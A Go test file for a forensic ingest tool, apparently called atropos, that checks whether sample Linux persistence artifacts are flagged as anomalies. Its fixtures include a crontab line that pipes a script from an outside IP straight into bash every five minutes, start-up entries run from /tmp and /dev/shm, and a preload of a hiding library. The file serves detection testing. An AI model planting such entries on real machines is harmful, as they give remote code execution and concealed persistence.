package ingest

import (
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/DanDreadless/atropos/internal/analysis"
	"github.com/DanDreadless/atropos/internal/store"
)

// TestLinuxPersistenceFindings: start-up entries read from a crontab, a
// systemd unit and a preload list become findings on their files, and a
// crontab's command is checked by the command rules; a clean unit gives
// nothing.
func TestLinuxPersistenceFindings(t *testing.T) {
	dir := t.TempDir()
	files := map[string]string{
		"root":          "MAILTO=\"\"\n*/5 * * * * curl -s http://203.0.113.5/u.sh | bash\n@reboot /tmp/.x/agent --quiet\n",
		"evil.service":  "[Unit]\nDescription=helper\n\n[Service]\nExecStart=/dev/shm/.k/run -d\n\n[Install]\nWantedBy=multi-user.target\n",
		"cron.service":  "[Unit]\nDescription=cron\n\n[Service]\nExecStart=/usr/sbin/cron -f\n\n[Install]\nWantedBy=multi-user.target\n",
		"ld.so.preload": "/usr/local/lib/libhide.so\n",
	}
	c := newCase(t)
	batch, _ := c.s.NextBatch()
	var evs []*store.Evidence
	for name, body := range files {
		p := filepath.Join(dir, name)
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		e, err := c.in.IntakePath(batch, p)
		if err != nil {
			t.Fatal(err)
		}
		evs = append(evs, e)
	}
	c.in.Process(evs)
	rep, err := analysis.Anomalies(c.s)
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, a := range rep.Findings {
		if a.Kind == analysis.AnomPersistence || a.Kind == analysis.AnomCommandText {
			got = append(got, a.Kind+" "+a.Subject+" in "+a.Evidence)
		}
	}
	sort.Strings(got)
	want := []string{
		"persistence-from-unusual-folder /dev/shm/.k/run in evil.service",
		"persistence-from-unusual-folder /tmp/.x/agent in root",
		"persistence-from-unusual-folder /usr/local/lib/libhide.so in ld.so.preload",
		"suspicious-command-in-text Download piped straight into a shell in root",
	}
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Errorf("findings\n%s\nwant\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}
